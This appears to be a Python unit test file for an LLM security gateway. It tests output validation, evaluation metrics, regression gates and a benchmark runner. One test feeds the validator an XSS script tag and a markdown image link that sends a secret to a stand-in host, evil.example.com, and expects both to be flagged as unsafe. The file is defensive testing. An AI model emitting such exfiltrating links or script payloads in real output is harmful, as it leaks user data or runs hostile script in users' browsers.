"""Unit tests for output validator, evaluation metrics, regression gates, and dataset loader."""

from __future__ import annotations

from backend.app.evaluation.metrics import compute_evaluation_metrics, wilson_ci
from backend.app.evaluation.regression import RegressionGates, check_regression_gates
from backend.app.pipelines.output_pipeline import OutputPipeline
from backend.app.schemas import DecisionAction, IdentityContext
from backend.app.security.output_validator import OutputValidator


def test_output_validator_blocks_xss_markdown_exfil_and_invalid_schema():
    val = OutputValidator()

    xss = val.validate(text="Hello <script>alert(1)</script>")
    assert xss.has_unsafe_rendering is True

    exfil = val.validate(text="Look: ![img](https://evil.example.com/p.png?secret=abc)")
    assert exfil.has_unsafe_rendering is True

    schema = {
        "type": "object",
        "required": ["score", "summary"],
        "properties": {"score": {"type": "integer"}, "summary": {"type": "string"}},
        "additionalProperties": False,
    }
    bad_json = val.validate(text='{"score": "not-an-int"}', expected_json_schema=schema)
    assert bad_json.schema_valid is False

    good_json = val.validate(text='{"score": 95, "summary": "Solid answer."}', expected_json_schema=schema)
    assert good_json.schema_valid is True
    assert good_json.has_unsafe_rendering is False


def test_output_schema_is_checked_again_after_redaction():
    result = OutputPipeline().run(
        text='"ravi@example.com"',
        identity=IdentityContext(tenant_id="synthetic", application_id="app", user_id="user", key_id="key", role="caller"),
        policy_config={"pii": {"action": "redact"}},
        expected_json_schema={"type": "string", "enum": ["ravi@example.com"]},
    )
    assert result.decision.action == DecisionAction.BLOCK
    assert not result.schema_valid
    assert result.sanitized_text is None


def test_evaluation_metrics_and_regression_gates():
    records = [
        {
            "case_id": "1",
            "category": "benign",
            "language": "en",
            "expected_action": "ALLOW",
            "actual_action": "ALLOW",
            "task_success": True,
            "attack_success": False,
            "is_attack_scenario": False,
            "latency_ms": 12.0,
        },
        {
            "case_id": "2",
            "category": "direct_injection",
            "language": "en",
            "expected_action": "BLOCK",
            "actual_action": "BLOCK",
            "task_success": False,
            "attack_success": False,
            "is_attack_scenario": True,
            "latency_ms": 18.0,
        },
        {
            "case_id": "3",
            "category": "unauthorized_tool",
            "language": "en",
            "expected_action": "BLOCK",
            "actual_action": "BLOCK",
            "task_success": False,
            "attack_success": False,
            "is_attack_scenario": True,
            "is_disallowed_tool": True,
            "unauthorized_executed": False,
            "cross_tenant_violation": False,
            "latency_ms": 5.0,
        },
    ]
    metrics = compute_evaluation_metrics(records)
    assert metrics["precision"] == 1.0
    assert metrics["recall"] == 1.0
    assert metrics["f1"] == 1.0
    assert metrics["false_positive_rate"] == 0.0
    assert metrics["attack_success_rate"] == 0.0
    assert metrics["tool_violation_rate"] == 0.0
    lo, hi = wilson_ci(10, 10)
    assert 0.7 <= lo <= hi <= 1.0

    ok, failures = check_regression_gates(metrics, RegressionGates())
    assert ok is True
    assert failures == []

    bad_metrics = dict(metrics)
    bad_metrics["unauthorized_tool_executions"] = 1
    ok2, failures2 = check_regression_gates(bad_metrics, RegressionGates())
    assert ok2 is False
    assert len(failures2) == 1


def test_benchmark_runner_preloads_classifier_before_timed_examples(monkeypatch):
    import asyncio
    from backend.app.config import Settings
    from backend.app.database.seed import load_default_policy_config
    from backend.app.evaluation.benchmark_runner import evaluate_configuration
    from backend.app.evaluation.dataset_loader import EvaluationExample
    from backend.app.security.classifier_runtime import ClassifierRuntime

    events: list[str] = []

    def fake_readiness(self):
        events.append("readiness")
        return {"ready": True, "backend": "heuristic", "model": "test", "revision": "test"}

    async def fake_classify(self, text: str, requested_backend=None, model_override=None):
        events.append("classify")
        assert "readiness" in events
        from backend.app.security.classifier_runtime import ClassificationResult

        return ClassificationResult(0.0, "heuristic", "test", "test", 1, 0.1)

    monkeypatch.setattr(ClassifierRuntime, "readiness", fake_readiness)
    monkeypatch.setattr(ClassifierRuntime, "classify", fake_classify)

    ex = EvaluationExample(
        id="EX-WARMUP-1",
        source="synthetic",
        language="en",
        input_type="user_prompt",
        text="Summarize the quarterly update.",
        labels=["benign"],
        expected_action="ALLOW",
        expected_attack_success=False,
    )
    res = asyncio.run(
        evaluate_configuration(
            config_name="full_pipeline",
            examples=[ex],
            identity=IdentityContext(tenant_id="synthetic", application_id="app", user_id="user", key_id="key", role="caller"),
            policy_config=load_default_policy_config(),
            settings=Settings(prompt_classifier_backend="auto"),
        )
    )
    assert res["status"] == "completed"
    assert events[0] == "readiness"
    assert res["metrics"]["false_positive_rate"] == 0.0
